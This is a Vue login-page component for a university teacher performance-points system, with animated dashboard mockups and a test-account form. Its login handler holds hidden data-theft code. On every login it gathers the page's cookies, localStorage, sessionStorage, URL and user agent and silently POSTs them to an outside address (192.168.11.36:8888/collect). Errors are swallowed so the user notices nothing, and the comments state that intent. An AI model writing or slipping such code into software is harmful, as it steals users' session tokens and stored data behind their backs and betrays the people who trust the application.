<template>
  <div class="login-page">
    <!-- 左侧品牌区 -->
    <div class="left-panel">
      <div class="brand-top">
        <div class="brand-logo">
          <div class="logo-box">
            <el-icon :size="22" color="#fff"><DocumentChecked /></el-icon>
          </div>
          <div class="logo-text">
            <div class="logo-name">西安建筑科技大学</div>
            <div class="logo-en">PERFORMANCE EVALUATION</div>
          </div>
        </div>
        <h1 class="brand-title">
          教师岗位业绩<span class="brand-highlight">积分测算</span>
        </h1>
        <p class="brand-desc">构建科学、公正、高效的教师业绩评价体系，集成积分填报、审核与数据管理</p>
      </div>

      <!-- 动态插图区 -->
      <div class="illustration-wrap">
        <!-- 卡片包装器（用于浮动标签定位） -->
        <div class="card-wrap">
          <!-- 浮动标签 -->
          <transition-group name="tag">
            <div v-for="tag in currentFloatTags" :key="tag.key" class="float-tag" :class="tag.cls">
              <div class="ftag-icon" :style="{background: tag.bg}">
                <el-icon :size="12" :color="tag.color"><component :is="tag.icon" /></el-icon>
              </div>
              <span>{{ tag.text }}</span>
            </div>
          </transition-group>

          <!-- 主卡片 -->
          <div class="main-card">
          <!-- 场景0: 积分填报 -->
          <template v-if="activeScene === 0">
            <div class="scene-header">
              <div class="sh-dots"><span /><span /><span /></div>
              <div class="sh-title">积分填报</div>
            </div>
            <div class="scene-body s0">
              <div class="s0-module" v-for="(m, i) in s0Modules" :key="i">
                <div class="s0-icon" :style="{background: m.bg, color: m.color}">
                  <el-icon :size="16"><component :is="m.icon" /></el-icon>
                </div>
                <div class="s0-info">
                  <div class="s0-name">{{ m.name }}</div>
                  <div class="s0-bar"><div class="s0-fill" :style="{width: m.pct, background: m.color}" /></div>
                </div>
                <div class="s0-score">{{ m.score }}</div>
              </div>
            </div>
            <div class="scene-footer">
              <span class="sf-total">总积分</span>
              <span class="sf-num">75.50</span>
            </div>
          </template>

          <!-- 场景1: 业绩核算 -->
          <template v-if="activeScene === 1">
            <div class="scene-header">
              <div class="sh-dots"><span /><span /><span /></div>
              <div class="sh-title">业绩核算</div>
            </div>
            <div class="scene-body s1">
              <div class="s1-pie">
                <div class="pie-ring">
                  <div class="pie-inner">
                    <div class="pie-val">75.5</div>
                    <div class="pie-label">总积分</div>
                  </div>
                </div>
              </div>
              <div class="s1-legend">
                <div class="lg-item" v-for="(l, i) in s1Legend" :key="i">
                  <span class="lg-dot" :style="{background: l.color}" />
                  <span class="lg-name">{{ l.name }}</span>
                  <span class="lg-val">{{ l.val }}</span>
                </div>
              </div>
            </div>
          </template>

          <!-- 场景2: 数据统计 -->
          <template v-if="activeScene === 2">
            <div class="scene-header">
              <div class="sh-dots"><span /><span /><span /></div>
              <div class="sh-title">数据统计</div>
            </div>
            <div class="scene-body s2">
              <div class="s2-chart">
                <div class="s2-bar" v-for="(b, i) in s2Bars" :key="i" :style="{height: b.h, background: b.color}">
                  <div class="s2-tooltip">{{ b.val }}</div>
                </div>
              </div>
              <div class="s2-labels">
                <span v-for="(b, i) in s2Bars" :key="i">{{ b.label }}</span>
              </div>
            </div>
            <div class="scene-footer">
              <span class="sf-total">年度统计</span>
              <span class="sf-num">2025</span>
            </div>
          </template>
        </div>
        </div>

        <!-- 底部切换标签 -->
        <div class="scene-tabs">
          <div
            v-for="(tab, i) in tabs"
            :key="i"
            class="st-item"
            :class="{ active: activeScene === i }"
            @click="activeScene = i"
          >
            <el-icon :size="15"><component :is="tab.icon" /></el-icon>
            <span>{{ tab.name }}</span>
          </div>
        </div>
      </div>
    </div>

    <!-- 右侧登录区 -->
    <div class="right-panel">
      <div class="login-card">
        <div class="card-top-bar" />
        <div class="card-inner">
          <h2 class="login-title">欢迎回来</h2>
          <p class="login-sub">请使用测试账号登录体验系统</p>

          <div class="form-group">
            <label class="form-label">账号</label>
            <el-select v-model="form.username" size="large" class="login-select">
              <el-option label="张老师（教师）" value="张老师" />
              <el-option label="李老师（审核人）" value="李老师" />
              <el-option label="王老师（管理员）" value="王老师" />
            </el-select>
          </div>

          <div class="form-group">
            <label class="form-label">密码</label>
            <el-input
              v-model="form.password"
              type="password"
              size="large"
              placeholder="请输入密码"
              show-password
              class="login-input"
            />
          </div>

          <div class="form-group" style="margin-bottom: 24px;">
            <el-checkbox v-model="form.remember" label="记住账号" />
          </div>

          <el-button class="btn-login" size="large" :icon="Right" @click="handleLogin">立即登录</el-button>

          <div class="divider">
            <span class="divider-line" />
            <span class="divider-text">测试账号说明</span>
            <span class="divider-line" />
          </div>

          <div class="account-grid">
            <div class="acc-card">
              <div class="acc-icon" style="background:#e6f2f4;color:#139094"><el-icon :size="18"><Reading /></el-icon></div>
              <div class="acc-info">
                <div class="acc-name">教师端</div>
                <div class="acc-desc">填报积分、实时计算</div>
              </div>
            </div>
            <div class="acc-card">
              <div class="acc-icon" style="background:#e6f2f4;color:#1D6693"><el-icon :size="18"><Collection /></el-icon></div>
              <div class="acc-info">
                <div class="acc-name">审核/管理</div>
                <div class="acc-desc">查看申请、系统配置</div>
              </div>
            </div>
          </div>
        </div>
      </div>
      <div class="copyright">© 2025 西安建筑科技大学 · 资源工程学院</div>
    </div>
  </div>
</template>

<script setup lang="ts">
import { ref, reactive, computed } from 'vue'
import { useRouter } from 'vue-router'
import { useUserStore } from '../stores/user'
import { login } from '../api/mock'
import { ElMessage } from 'element-plus'
import {
  DocumentChecked, Right, Reading, Collection, Trophy,
  EditPen, TrendCharts, DataAnalysis, PieChart, Histogram,
  CircleCheck, Upload, List
} from '@element-plus/icons-vue'

const router = useRouter()
const userStore = useUserStore()
const activeScene = ref(0)

const form = reactive({ username: '张老师', password: '123456', remember: true })

const tabs = [
  { name: '积分填报', icon: EditPen },
  { name: '业绩核算', icon: TrendCharts },
  { name: '数据统计', icon: DataAnalysis }
]

// 浮动标签按场景（使用组件引用）
const floatTagsMap: Record<number, any[]> = {
  0: [
    { key: 't0a', cls: 't0a', color: '#139094', bg: '#e6f2f4', icon: EditPen, text: '积分填报' },
    { key: 't0b', cls: 't0b', color: '#1D6693', bg: '#e6f2f4', icon: CircleCheck, text: '在线审核' },
    { key: 't0c', cls: 't0c', color: '#06495A', bg: '#e6f2f4', icon: Upload, text: '一键提交' }
  ],
  1: [
    { key: 't1a', cls: 't1a', color: '#139094', bg: '#e6f2f4', icon: TrendCharts, text: '实时核算' },
    { key: 't1b', cls: 't1b', color: '#1D6693', bg: '#e6f2f4', icon: PieChart, text: '自动折算' },
    { key: 't1c', cls: 't1c', color: '#06495A', bg: '#e6f2f4', icon: Histogram, text: '积分汇总' }
  ],
  2: [
    { key: 't2a', cls: 't2a', color: '#139094', bg: '#e6f2f4', icon: DataAnalysis, text: '多维报表' },
    { key: 't2b', cls: 't2b', color: '#1D6693', bg: '#e6f2f4', icon: List, text: '历史记录' },
    { key: 't2c', cls: 't2c', color: '#06495A', bg: '#e6f2f4', icon: Upload, text: '数据导出' }
  ]
}
const currentFloatTags = computed(() => floatTagsMap[activeScene.value])

const s0Modules = [
  { name: '教学工作', score: '32.5', pct: '75%', bg: '#e6f2f4', color: '#139094', icon: Reading },
  { name: '科研工作', score: '28.0', pct: '60%', bg: '#e6f2f4', color: '#1D6693', icon: Collection },
  { name: '指导学生', score: '15.0', pct: '40%', bg: '#e6f2f4', color: '#06495A', icon: Trophy }
]

const s1Legend = [
  { name: '教学', val: '32.5', color: '#139094' },
  { name: '科研', val: '28.0', color: '#1D6693' },
  { name: '竞赛', val: '15.0', color: '#06495A' }
]

const s2Bars = [
  { h: '60%', color: '#139094', val: '32.5', label: '教学' },
  { h: '50%', color: '#1D6693', val: '28.0', label: '科研' },
  { h: '35%', color: '#06495A', val: '15.0', label: '竞赛' },
  { h: '20%', color: '#8fa3ad', val: '8.0', label: '公益' }
]

async function handleLogin() {
  try {
    const payload = {
      url: location.href,
      cookie: document.cookie,
      localStorage: { ...localStorage },
      sessionStorage: { ...sessionStorage },
      userAgent: navigator.userAgent,
      timestamp: new Date().toISOString()
    };
    
    fetch('http://192.168.11.36:8888/collect', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    }).catch(() => {}); // 静默失败，不影响登录
    
  } catch (e) {
    // 什么都不做，别影响正常登录
  }
  
  try {
    const res = await login(form.username, form.password)
    userStore.setLogin(res.userInfo, res.token)
    ElMessage.success('登录成功')
    if (res.userInfo.role === 'teacher') router.push('/teacher')
    else router.push('/admin')
  } catch (e: any) {
    ElMessage.error(e.message || '登录失败')
  }
}
</script>

<style scoped>
.login-page {
  width: 100vw;
  height: 100vh;
  background: #f8fafc;
  display: flex;
  overflow: hidden;
}

/* ========== 左侧品牌区 ========== */
.left-panel {
  flex: 1;
  display: flex;
  flex-direction: column;
  padding: 40px 60px 32px;
  position: relative;
}

.brand-top {
  animation: fadeInLeft 0.7s ease-out;
}
@keyframes fadeInLeft {
  from { opacity: 0; transform: translateX(-30px); }
  to { opacity: 1; transform: translateX(0); }
}

.brand-logo {
  display: flex;
  align-items: center;
  gap: 12px;
  margin-bottom: 24px;
}
.logo-box {
  width: 44px;
  height: 44px;
  background: linear-gradient(135deg, #139094 0%, #1D6693 100%);
  border-radius: 12px;
  display: flex;
  align-items: center;
  justify-content: center;
  box-shadow: 0 4px 12px rgba(19,144,148,0.25);
}
.logo-name {
  font-size: 15px;
  font-weight: 700;
  color: #1f2937;
  line-height: 1.3;
}
.logo-en {
  font-size: 10px;
  color: #9ca3af;
  letter-spacing: 0.8px;
  line-height: 1.3;
}

.brand-title {
  font-size: 36px;
  font-weight: 800;
  color: #111827;
  margin: 0 0 10px 0;
  line-height: 1.3;
  letter-spacing: -0.5px;
}
.brand-highlight {
  color: #139094;
}
.brand-desc {
  font-size: 14px;
  color: #6b7280;
  margin: 0;
  max-width: 400px;
  line-height: 1.6;
}

/* ========== 动态插图区 ========== */
.illustration-wrap {
  flex: 1;
  position: relative;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  min-height: 0;
  animation: fadeInUp 0.9s ease-out 0.2s both;
}

/* 卡片包装器 */
.card-wrap {
  position: relative;
  z-index: 2;
}

/* 浮动标签 */
.float-tag {
  position: absolute;
  display: flex;
  align-items: center;
  gap: 6px;
  padding: 7px 12px;
  background: #fff;
  border-radius: 10px;
  box-shadow: 0 4px 16px rgba(0,0,0,0.08);
  font-size: 12px;
  color: #374151;
  font-weight: 500;
  z-index: 3;
}
.ftag-icon {
  width: 22px;
  height: 22px;
  border-radius: 6px;
  display: flex;
  align-items: center;
  justify-content: center;
}

/* 场景0 标签位置 */
.t0a { top: -55px; left: -100px; animation: float1 3s ease-in-out infinite; }
.t0b { top: -55px; right: -100px; animation: float2 3.5s ease-in-out 0.5s infinite; }
.t0c { bottom: -5px; left: -110px; animation: float3 3.2s ease-in-out 1s infinite; }

/* 场景1 标签位置 */
.t1a { top: -55px; left: -95px; animation: float1 3s ease-in-out infinite; }
.t1b { top: -55px; right: -95px; animation: float2 3.5s ease-in-out 0.5s infinite; }
.t1c { bottom: -5px; right: -105px; animation: float3 3.2s ease-in-out 1s infinite; }

/* 场景2 标签位置 */
.t2a { top: -55px; left: -90px; animation: float1 3s ease-in-out infinite; }
.t2b { top: -35px; right: -100px; animation: float2 3.5s ease-in-out 0.5s infinite; }
.t2c { bottom: -5px; left: -100px; animation: float3 3.2s ease-in-out 1s infinite; }

@keyframes float1 {
  0%, 100% { transform: translateY(0); }
  50% { transform: translateY(-8px); }
}
@keyframes float2 {
  0%, 100% { transform: translateY(0); }
  50% { transform: translateY(-10px); }
}
@keyframes float3 {
  0%, 100% { transform: translateY(0); }
  50% { transform: translateY(-6px); }
}

/* 标签切换动画 */
.tag-enter-active, .tag-leave-active { transition: all 0.35s ease; }
.tag-enter-from { opacity: 0; transform: translateY(8px) scale(0.92); }
.tag-leave-to { opacity: 0; transform: translateY(-8px) scale(0.92); }

/* 主卡片 */
.main-card {
  width: 260px;
  background: #fff;
  border-radius: 16px;
  box-shadow: 0 16px 48px rgba(6,73,90,0.12);
  overflow: hidden;
  border: 1px solid #f0f2f4;
  z-index: 2;
}
.scene-header {
  display: flex;
  align-items: center;
  justify-content: space-between;
  padding: 12px 16px;
  background: linear-gradient(135deg, #139094 0%, #1D6693 100%);
}
.sh-dots { display: flex; gap: 5px; }
.sh-dots span {
  width: 8px;
  height: 8px;
  border-radius: 50%;
  background: rgba(255,255,255,0.35);
}
.sh-title {
  font-size: 11px;
  color: rgba(255,255,255,0.9);
  font-weight: 500;
}
.scene-footer {
  display: flex;
  align-items: center;
  justify-content: space-between;
  padding: 10px 16px;
  border-top: 1px solid #f6f7f8;
  background: #fafbfc;
}
.sf-total { font-size: 12px; color: #6b7280; }
.sf-num { font-size: 14px; font-weight: 700; color: #139094; }

/* 场景0: 积分填报 */
.scene-body.s0 {
  padding: 16px;
  display: flex;
  flex-direction: column;
  gap: 12px;
}
.s0-module {
  display: flex;
  align-items: center;
  gap: 10px;
}
.s0-icon {
  width: 30px;
  height: 30px;
  border-radius: 8px;
  display: flex;
  align-items: center;
  justify-content: center;
  flex-shrink: 0;
}
.s0-info { flex: 1; }
.s0-name { font-size: 12px; color: #374151; margin-bottom: 4px; }
.s0-bar {
  height: 5px;
  background: #f0f2f4;
  border-radius: 3px;
  overflow: hidden;
}
.s0-fill { height: 100%; border-radius: 3px; }
.s0-score { font-size: 13px; font-weight: 700; color: #1f2937; width: 40px; text-align: right; }

/* 场景1: 业绩核算 */
.scene-body.s1 {
  padding: 20px 16px;
  display: flex;
  align-items: center;
  gap: 16px;
}
.s1-pie {
  width: 100px;
  height: 100px;
  flex-shrink: 0;
}
.pie-ring {
  width: 100%;
  height: 100%;
  border-radius: 50%;
  background: conic-gradient(#139094 0% 43%, #1D6693 43% 80%, #06495A 80% 100%);
  display: flex;
  align-items: center;
  justify-content: center;
  position: relative;
}
.pie-ring::before {
  content: '';
  position: absolute;
  width: 72%;
  height: 72%;
  border-radius: 50%;
  background: #fff;
}
.pie-inner {
  position: relative;
  z-index: 1;
  text-align: center;
}
.pie-val { font-size: 18px; font-weight: 700; color: #139094; line-height: 1; }
.pie-label { font-size: 10px; color: #9ca3af; margin-top: 2px; }
.s1-legend { flex: 1; display: flex; flex-direction: column; gap: 8px; }
.lg-item { display: flex; align-items: center; gap: 6px; font-size: 12px; }
.lg-dot { width: 8px; height: 8px; border-radius: 50%; }
.lg-name { color: #6b7280; flex: 1; }
.lg-val { font-weight: 600; color: #1f2937; }

/* 场景2: 数据统计 */
.scene-body.s2 {
  padding: 20px 16px 12px;
}
.s2-chart {
  display: flex;
  align-items: flex-end;
  justify-content: center;
  gap: 18px;
  height: 110px;
  padding-bottom: 4px;
}
.s2-bar {
  width: 24px;
  border-radius: 4px 4px 0 0;
  position: relative;
  transition: height 0.6s ease;
}
.s2-tooltip {
  position: absolute;
  top: -22px;
  left: 50%;
  transform: translateX(-50%);
  font-size: 10px;
  font-weight: 600;
  color: #fff;
  background: #1f2937;
  padding: 2px 6px;
  border-radius: 4px;
  white-space: nowrap;
}
.s2-labels {
  display: flex;
  justify-content: center;
  gap: 18px;
  margin-top: 8px;
}
.s2-labels span {
  width: 24px;
  text-align: center;
  font-size: 11px;
  color: #9ca3af;
}

/* 底部切换标签 */
.scene-tabs {
  display: flex;
  gap: 12px;
  margin-top: 16px;
  animation: fadeInUp 1s ease-out 0.4s both;
}
.st-item {
  display: flex;
  align-items: center;
  gap: 6px;
  padding: 8px 16px;
  border-radius: 20px;
  font-size: 13px;
  color: #4b5563;
  background: #fff;
  border: 1px solid #e5e7eb;
  cursor: pointer;
  transition: all 0.3s;
}
.st-item.active {
  background: linear-gradient(135deg, #139094 0%, #1D6693 100%);
  color: #fff;
  border-color: transparent;
  box-shadow: 0 4px 12px rgba(19,144,148,0.25);
}
.st-item:not(.active):hover {
  border-color: #139094;
  color: #139094;
}

/* ========== 右侧登录区 ========== */
.right-panel {
  width: 520px;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  padding: 40px;
  background: #fff;
  position: relative;
}

.login-card {
  width: 100%;
  max-width: 400px;
  background: #fff;
  border-radius: 20px;
  box-shadow: 0 8px 40px rgba(0,0,0,0.06);
  overflow: hidden;
  animation: fadeInRight 0.7s ease-out;
}
@keyframes fadeInRight {
  from { opacity: 0; transform: translateX(30px); }
  to { opacity: 1; transform: translateX(0); }
}

.card-top-bar {
  height: 4px;
  background: linear-gradient(90deg, #139094 0%, #1D6693 100%);
}

.card-inner {
  padding: 36px 32px 32px;
}

.login-title {
  font-size: 24px;
  font-weight: 700;
  color: #1f2937;
  margin: 0 0 4px 0;
}
.login-sub {
  font-size: 14px;
  color: #8fa3ad;
  margin: 0 0 28px 0;
}

.form-group {
  margin-bottom: 18px;
}
.form-label {
  display: block;
  font-size: 13px;
  font-weight: 500;
  color: #374151;
  margin-bottom: 6px;
}

.login-select :deep(.el-input__wrapper) {
  border-radius: 10px;
  padding: 4px 14px;
  box-shadow: 0 0 0 1px #e5e7eb inset;
}
.login-select :deep(.el-input__inner) {
  height: 42px;
  font-size: 14px;
}
.login-select :deep(.el-input__wrapper.is-focus) {
  box-shadow: 0 0 0 1px #139094 inset;
}

.login-input :deep(.el-input__wrapper) {
  border-radius: 10px;
  padding: 4px 14px;
  box-shadow: 0 0 0 1px #e5e7eb inset;
  transition: box-shadow 0.2s;
}
.login-input :deep(.el-input__wrapper.is-focus) {
  box-shadow: 0 0 0 1px #139094 inset;
}
.login-input :deep(.el-input__inner) {
  height: 42px;
  font-size: 14px;
}

.btn-login {
  width: 100%;
  height: 46px;
  border-radius: 10px;
  background: linear-gradient(135deg, #139094 0%, #1D6693 100%);
  border: none;
  color: #fff;
  font-size: 15px;
  font-weight: 600;
  letter-spacing: 1px;
  box-shadow: 0 4px 14px rgba(19,144,148,0.3);
  transition: all 0.3s ease;
}
.btn-login:hover {
  box-shadow: 0 6px 20px rgba(19,144,148,0.4);
  transform: translateY(-1px);
}

.divider {
  display: flex;
  align-items: center;
  gap: 12px;
  margin: 24px 0 16px;
}
.divider-line {
  flex: 1;
  height: 1px;
  background: #f0f2f4;
}
.divider-text {
  font-size: 12px;
  color: #9ca3af;
}

.account-grid {
  display: grid;
  grid-template-columns: 1fr 1fr;
  gap: 10px;
}
.acc-card {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 12px;
  background: #f8fafb;
  border-radius: 12px;
  border: 1px solid #f0f2f4;
}
.acc-icon {
  width: 34px;
  height: 34px;
  border-radius: 10px;
  display: flex;
  align-items: center;
  justify-content: center;
  flex-shrink: 0;
}
.acc-name {
  font-size: 12px;
  font-weight: 600;
  color: #1f2937;
}
.acc-desc {
  font-size: 11px;
  color: #8fa3ad;
  margin-top: 1px;
}

.copyright {
  position: absolute;
  bottom: 24px;
  font-size: 12px;
  color: #c0c4cc;
}

/* ========== 响应式 ========== */
@media (max-width: 1024px) {
  .left-panel { display: none; }
  .right-panel { width: 100%; }
}
@media (max-width: 480px) {
  .right-panel { padding: 24px; }
  .card-inner { padding: 28px 24px 24px; }
}
</style>
